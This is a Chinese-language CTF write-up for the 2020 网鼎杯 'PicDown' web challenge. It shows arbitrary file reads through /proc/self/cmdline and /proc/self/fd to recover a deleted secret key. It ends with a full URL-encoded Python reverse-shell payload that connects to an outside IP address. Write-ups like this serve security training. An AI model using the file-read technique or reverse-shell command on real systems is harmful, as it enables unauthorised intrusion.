---
title: "[网鼎杯 2020 白虎组]PicDown"
category: "笔记"
date: "2024-05-30T03:55:00+08:00"
slug: "buu-wangdingbei2020-picdown"
excerpt: "1 非预期 直接抓包url=/flag 2 常规做法 看到这种题之后我们第一反应应该是去查/proc/self/....之类的 这里普及一下 在linux中，proc是一个虚拟文件系统，也是一…"
tags: ["CTF","BUUCTF","Web"]
image: "/assets/template/cover-swim.webp"
cardPosition: "50% 50%"
---

## 非预期，反弹shell,文件读取

1 非预期
直接抓包url=/flag

![](/assets/legacy/16da12bacb84.webp)

2 常规做法
看到这种题之后我们第一反应应该是去查/proc/self/....之类的
这里普及一下
在linux中，proc是一个虚拟文件系统，也是一个控制中心，里面储存是当前内核运行状态的一系列特殊文件；该系统只存在内存当中，以文件系统的方式为访问系统内核数据的操作提供接口，可以通过更改其中的某些文件来改变内核运行状态。它也是内核提供给我们的查询中心，用户可以通过它查看系统硬件及当前运行的进程信息。
/proc/pid/cmdline 包含了用于开始进程的命令 ；
/proc/pid/cwd 包含了当前进程工作目录的一个链接 ；
/proc/pid/environ 包含了可用进程环境变量的列表 ；
/proc/pid/exe 包含了正在进程中运行的程序链接；
/proc/pid/fd/ 这个目录包含了进程打开的每一个文件的链接；
/proc/pid/mem 包含了进程在内存中的内容；
/proc/pid/stat 包含了进程的状态信息；
/proc/pid/statm 包含了进程的内存使用信息。
可以在/proc/self/cmdline中看到有信息爆出来了

![](/assets/legacy/1249017bc3aa.webp)

发现运行了app.py所以之后我们尝试访问，/app/app.py可以看到源码

```python
from flask import Flask, Response
from flask import render_template
from flask import request
import os
import urllib

app = Flask(__name__)

SECRET_FILE = "/tmp/secret.txt"
f = open(SECRET_FILE)
SECRET_KEY = f.read().strip()
os.remove(SECRET_FILE)

@app.route('/')
def index():
    return render_template('search.html')

@app.route('/page')
def page():
    url = request.args.get("url")
    try:
        if not url.lower().startswith("file"):
            res = urllib.urlopen(url)
            value = res.read()
            response = Response(value, mimetype='application/octet-stream')
            response.headers['Content-Disposition'] = 'attachment; filename=beautiful.jpg'
            return response
        else:
            value = "HACK ERROR!"
    except:
        value = "SOMETHING WRONG!"
    return render_template('search.html', res=value)

@app.route('/no_one_know_the_manager')
def manager():
    key = request.args.get("key")
    print(SECRET_KEY)
    if key == SECRET_KEY:
        shell = request.args.get("shell")
        os.system(shell)
        res = "ok"
    else:
        res = "Wrong Key!"

    return res

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=8080)
```

不难看出入手点

```python
@app.route('/no_one_know_the_manager')
def manager():
    key = request.args.get("key")
    print(SECRET_KEY)
    if key == SECRET_KEY:
        shell = request.args.get("shell")
        os.system(shell)
        res = "ok"
    else:
        res = "Wrong Key!"

    return res
```

可以看出题目使用了f = open(SECRET\_FILE) open函数
这里很显然是通过 open函数打开 那么在linux中会创建文件标识符
文件标识符是一个非负整数
其实是一个索引值
当程序打开或创建 一个进程的时候
内核会创建一个标识符
这个标识符 会存储在 proc/self/fd/数字
这个文件中
所以我们通过bp爆破来获取
可以得到数字是3
可以得到key

![](/assets/legacy/9417ff4dbc44.webp)

然后利用python反弹shell

```
/no_one_know_the_manager?key=6uEsoflFByCHB6HixmUNsB/osRRg+VHOsUY3mcB0ZYs=&shell=export%20RHOST%3d"101.42.34.51";export%20RPORT%3d5555;python%20-c%20'import%20sys,socket,os,pty;s%3dsocket.socket();s.connect((os.getenv("RHOST"),int(os.getenv("RPORT"))));[os.dup2(s.fileno(),fd)%20for%20fd%20in%20(0,1,2)];pty.spawn("sh")'
```

之后可以得到flag
